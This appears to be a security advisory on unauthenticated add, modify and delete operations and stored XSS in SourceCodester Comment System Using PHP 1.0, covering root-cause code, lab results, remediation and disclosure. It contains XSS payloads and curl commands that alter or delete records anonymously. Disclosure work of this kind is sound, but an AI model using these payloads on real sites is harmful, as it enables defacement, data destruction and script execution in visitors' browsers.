# SourceCodester Comment System Using PHP 1.0 — Unauthenticated Add/Modify/Delete + Stored XSS

Advisory for **SourceCodester Comment System Using PHP** v1.0
(<https://www.sourcecodester.com/php/16994/comment-system-using-php-source-code.html>,
submitted 2023-11-17 by *rems*, 8 PHP files, database `comment_db`, tables `tbl_comment` + `tbl_reply`).

> **Not to be confused with** the unrelated *Comment System in PHP/MySQLi* (nid 14713, janobe,
> table `tbl_comments`, file `post_comment.php`, CVE-2026-8126 / CVE-2023-2922). That is a
> different code base with a different schema and different endpoints.

The application ships **no authentication, no session, no CSRF token and no ownership check at
all** — `grep -E "session_start|login|csrf|token"` over all 8 PHP files returns 0 hits (the only
`password` occurrence is the DB password in `conn/conn.php`). Every write endpoint therefore
accepts anonymous POSTs/GETs from anyone, on anyone's content; the two read sinks print user
input without escaping.

TL;DR — a single unauthenticated request can add, rewrite or delete any comment or reply, and
the stored HTML is rendered unescaped on the public home page.

---

## 0. Index — one vulnerability per script

| ID | Class / CWE | Component | Affected | Script |
|---|---|---|---|---|
| **V-1** | CWE-79 Stored XSS (unauthenticated write) | `endpoint/add-comment.php:6,11,14` → `index.php:156,157` | 1.0 | `check_v1_add_comment_xss.py` |
| **V-2** | CWE-862 Missing Authorization (unauth modify comment) | `endpoint/update-comment.php:5-17` | 1.0 | `check_v2_update_comment_unauth.py` |
| **V-3** | CWE-862 Missing Authorization (unauth delete comment, cascades replies) | `endpoint/delete-comment.php:4-14` | 1.0 | `check_v3_delete_comment_unauth.py` |
| **V-4** | CWE-79 Stored XSS (unauthenticated write, reply) | `endpoint/add-reply.php:7,8,12` → `index.php:185,186` | 1.0 | `check_v4_add_reply_xss.py` |
| **V-5** | CWE-862 Missing Authorization (unauth modify reply) | `endpoint/update-reply.php:5-17` | 1.0 | `check_v5_update_reply_unauth.py` |
| **V-6** | CWE-862 Missing Authorization (unauth delete reply) | `endpoint/delete-reply.php:4-11` | 1.0 | `check_v6_delete_reply_unauth.py` |
| — | runner | — | — | `run_all.py` |

Each script is standalone (Python 3, standard library only) and **non-destructive by default**:
it probes with a non-existent record id (0 rows affected) or with a missing field, so the
write handler is confirmed to run anonymously without changing data.
Add `--write` to perform the real state change; in that mode the script writes a clearly
synthetic marker (`audit-...`) and restores/deletes it afterwards so the database is unchanged.

Exit codes: `0` no issue, `1` vulnerable, `2` inconclusive/error.

---

## 1. Root cause

`index.php` renders stored user content raw:

```php
// index.php:156-157
<strong id="commentator-<?= $commentID ?>"><?= $commentator ?></strong> ...
<p id="comment-<?= $commentID ?>"><?= $comment ?></p>
// index.php:185-186
<strong id="replier-<?= $replyID ?>"><?= $replier ?></strong> ...
<p id="reply-<?= $replyID ?>"><?= $reply ?></p>
```

and the write endpoints are bare:

```php
// endpoint/add-comment.php:4-17
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_POST['commentator'], $_POST['comment'])) {
        $commentator = $_POST['commentator'];
        $comment = $_POST['comment'];
        $stmt = $conn->prepare("INSERT INTO tbl_comment (commentator, comment, time_date_comment) VALUES (:commentator, :comment, :time_date_comment)");
        ...
```

```php
// endpoint/delete-comment.php:4-14   — GET, no session check, no CSRF, no ownership check
if (isset($_GET['comment'])) {
    $commentID = $_GET['comment'];
    $stmt = $conn->prepare("DELETE FROM tbl_comment WHERE tbl_comment_id = :tbl_comment_id");
    ...
    $stmtReply = $conn->prepare("DELETE FROM tbl_reply WHERE tbl_comment_id = :tbl_comment_id");
```

No file in the project calls `session_start()`, authenticates a user, checks a CSRF token or
verifies that the caller owns the record. Ids are bound with `PDO::PARAM_INT`/`PARAM_STR`
(prepared statements are used correctly), so the issue is *authorization and output encoding*,
not injection — no SQL injection is claimed here.

## 2. Local lab — what was actually observed

Target: PHP 8.3.6 + MariaDB 10.11, `php -S 127.0.0.1:8098`, database seeded from the bundled
`comment_db.sql` (2 comments, 1 reply), **no cookies sent** for any request.

| Check | Request | Observed |
|---|---|---|
| V-1 | `POST /endpoint/add-comment.php` commentator=`<img src=x onerror=alert(document.domain)>` comment=`<svg/onload=alert(1)>` | new row id=6; `GET /index.php` contains `<p id="comment-6"><img src=x onerror=alert(document.domain)>`, and in a real browser the page title becomes `XSS_OK` |
| V-2 | `POST /endpoint/update-comment.php` tbl_comment_id=1 commentator=`pwned` comment=`pwned-by-unauth` | `1  pwned  pwned-by-unauth` in `tbl_comment` |
| V-3 | `GET /endpoint/delete-comment.php?comment=1` | comment 1 and both of its replies deleted (2 replies → 0 rows) |
| V-4 | `POST /endpoint/add-reply.php` tbl_comment_id=2 replier=`<svg/onload=alert(2)>` reply=`anon-reply-xss` | new reply id=3; `index.php` renders `<p id="reply-3">anon-reply-xss` |
| V-5 | `POST /endpoint/update-reply.php` tbl_reply_id=1 replier=`anon-hacked` reply=`edited-by-anon` | row updated |
| V-6 | `GET /endpoint/delete-reply.php?reply=3` | 1 row → 0 |
| negative control | `GET /endpoint/add-comment.php` (no POST body) | no state change (row count unchanged) |

Full transcript: `lab_verify_output.txt`, `lab_verify_cascade.txt`.

## 3. Detection (copy-paste)

```bash
BASE="http://<host>/comment-system"          # deployment path of the app

# V-1: reachability probe (0 side effects — missing field branch)
curl -s -X POST -d 'commentator=x' "$BASE/endpoint/add-comment.php"
#  expected: "Please fill in all fields!" page with HTTP 200 (no login redirect)

# V-2 / V-5: reachability probe, non-existent id → UPDATE affects 0 rows
curl -s -X POST -d 'tbl_comment_id=999999&commentator=x&comment=x' "$BASE/endpoint/update-comment.php"
curl -s -X POST -d 'tbl_reply_id=999999&replier=x&reply=x'         "$BASE/endpoint/update-reply.php"
#  expected: "Comment Added Successfully!" / "Reply Updated Successfully!" alert

# V-3 / V-6: non-existent id → DELETE affects 0 rows
curl -s "$BASE/endpoint/delete-comment.php?comment=999999"
curl -s "$BASE/endpoint/delete-reply.php?reply=999999"
#  expected: "Comment Deleted Successfully" / "Reply Deleted Successfully"

# Real side effect (only on your own test instance):
curl -s --data-urlencode 'commentator=audit' \
        --data-urlencode 'comment=<img src=x onerror=document.title="XSS_OK">' \
        "$BASE/endpoint/add-comment.php"
curl -s "$BASE/index.php" | grep -F '<img src=x onerror='
```

## 4. Remediation

1. Require an authenticated session (or, if anonymous comments are intended, do not offer
   edit/delete at all without a per-author token).
2. Bind every write to the author: `DELETE ... WHERE tbl_comment_id=? AND user_id=?` and ignore
   requests whose session does not own the row.
3. Replace GET deletes with POST + CSRF token (same-site cookie alone is not sufficient).
4. Encode all output: `<?= htmlspecialchars($comment, ENT_QUOTES, 'UTF-8') ?>` at
   `index.php:156,157,185,186`.

## 5. Timeline / disclosure

| Date | Event |
|---|---|
| 2026-12-17 | Lab verification on PHP 8.3.6 / MariaDB 10.11, package downloaded from the vendor page above (zip sha256 `e65301ad2bb27c0744cbf83cbb97ffc2f7eaed875586ddc51845bd6e7314e069`) |
| 2026-12-17 | Reported to VulDB (source files publicly distributed by SourceCodester; no vendor security contact exists) |

No public instance was tested; all evidence is from a local lab seeded with the bundled
`comment_db.sql`.

## 6. License

MIT — see `LICENSE`.
